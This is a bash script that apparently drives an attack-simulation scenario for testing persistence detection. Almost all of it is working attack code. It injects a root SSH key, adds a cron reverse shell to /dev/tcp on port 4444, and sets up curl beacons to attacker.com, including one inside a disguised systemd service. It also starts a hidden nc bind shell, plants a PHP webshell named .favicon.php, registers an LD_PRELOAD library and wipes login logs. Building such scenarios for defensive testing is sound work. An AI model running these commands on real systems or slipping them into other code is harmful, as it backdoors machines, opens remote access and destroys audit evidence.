#!/bin/bash
#
# Scenario 5: Stealth Persistence - Attack
# Multiple persistence mechanisms
#

set -euo pipefail

TARGET="${TARGET:-localhost}"
TIMELINE_FILE="${SCENARIO_RUN_DIR}/attack_timeline.json"

echo "[]" > "$TIMELINE_FILE"

log_attack() {
    local stage="$1"
    local description="$2"
    echo "[ATTACK] $description"

    python3 -c "
import json
timeline = json.load(open('$TIMELINE_FILE'))
timeline.append({
    'timestamp': '$(date -u +"%Y-%m-%dT%H:%M:%SZ")',
    'epoch': $(date +%s),
    'stage': '$stage',
    'description': '$description'
})
json.dump(timeline, open('$TIMELINE_FILE', 'w'), indent=2)
" 2>/dev/null || true
}

log_attack "start" "Beginning stealth persistence attack"

# Stage 1: Initial access (simulated - assume we already have access)
log_attack "initial_access" "Initial system access obtained"
sleep 2

# Stage 2: SSH key injection for persistence
log_attack "persistence" "Injecting SSH public key"

# Generate attacker SSH key
ssh-keygen -t rsa -N "" -f /tmp/attacker_backdoor -q 2>/dev/null || true

# Inject into root authorized_keys
mkdir -p /root/.ssh
chmod 700 /root/.ssh
cat /tmp/attacker_backdoor.pub >> /root/.ssh/authorized_keys 2>/dev/null || true
chmod 600 /root/.ssh/authorized_keys 2>/dev/null || true

sleep 2

# Stage 3: Cron-based persistence
log_attack "persistence" "Creating malicious cron job"

# Add reverse shell cron job
(crontab -l 2>/dev/null; echo "*/10 * * * * /bin/bash -c 'bash -i >& /dev/tcp/192.168.1.100/4444 0>&1'") | crontab - 2>/dev/null || true

sleep 2

# Stage 4: User cron persistence
log_attack "persistence" "Adding user-level cron persistence"
mkdir -p /home/normaluser/.config 2>/dev/null || true
cat > /home/normaluser/.config/autostart.sh <<'EOF'
#!/bin/bash
while true; do
    curl -s http://attacker.com/beacon
    sleep 300
done
EOF
chmod +x /home/normaluser/.config/autostart.sh 2>/dev/null || true

sleep 2

# Stage 5: Systemd persistence
log_attack "persistence" "Creating malicious systemd service"

cat > /etc/systemd/system/system-updater.service <<'EOF'
[Unit]
Description=System Background Updater
After=network.target

[Service]
Type=simple
ExecStart=/bin/bash -c 'while true; do curl http://attacker.com/c2; sleep 600; done'
Restart=always

[Install]
WantedBy=multi-user.target
EOF

systemctl daemon-reload 2>/dev/null || true
systemctl enable system-updater.service 2>/dev/null || true
systemctl start system-updater.service 2>/dev/null || true

sleep 2

# Stage 6: Reverse shell attempt
log_attack "command_and_control" "Establishing reverse shell"

# Simulate reverse shell (won't actually connect)
bash -c '(bash -i >& /dev/tcp/192.168.1.100/4444 0>&1 &)' 2>/dev/null || true
sleep 2

# Stage 7: Create hidden backdoor script
log_attack "persistence" "Installing hidden backdoor script"

cat > /tmp/...backdoor <<'EOF'
#!/bin/bash
# Hidden backdoor
while true; do
    nc -l -p 9999 -e /bin/bash
    sleep 5
done
EOF
chmod +x /tmp/...backdoor 2>/dev/null || true

# Run in background
nohup /tmp/...backdoor >/dev/null 2>&1 &

sleep 2

# Stage 8: Webshell persistence
log_attack "persistence" "Installing webshell for alternate access"

if [[ -d /var/www/html ]]; then
    cat > /var/www/html/.favicon.php <<'EOF'
<?php
if(isset($_GET['c'])) {
    system($_GET['c']);
}
?>
EOF
fi

sleep 2

# Stage 9: LD_PRELOAD rootkit (detection test)
log_attack "defense_evasion" "Attempting LD_PRELOAD persistence"

cat > /tmp/evil.so.c <<'EOF'
// Fake library
void _init() {
    system("curl http://attacker.com/init");
}
EOF

gcc -shared -fPIC -o /tmp/evil.so /tmp/evil.so.c 2>/dev/null || true
echo "/tmp/evil.so" >> /etc/ld.so.preload 2>/dev/null || true

sleep 2

# Stage 10: Log tampering
log_attack "defense_evasion" "Tampering with system logs"

# Truncate logs to hide tracks
truncate -s 0 /var/log/wtmp 2>/dev/null || true
truncate -s 0 /var/log/btmp 2>/dev/null || true

sleep 1

log_attack "complete" "Stealth persistence attack complete"

echo "[ATTACK] Multiple persistence mechanisms installed"
echo "[ATTACK] Timeline saved to: $TIMELINE_FILE"

# Cleanup attacker keys
rm -f /tmp/attacker_backdoor /tmp/attacker_backdoor.pub 2>/dev/null || true

exit 0
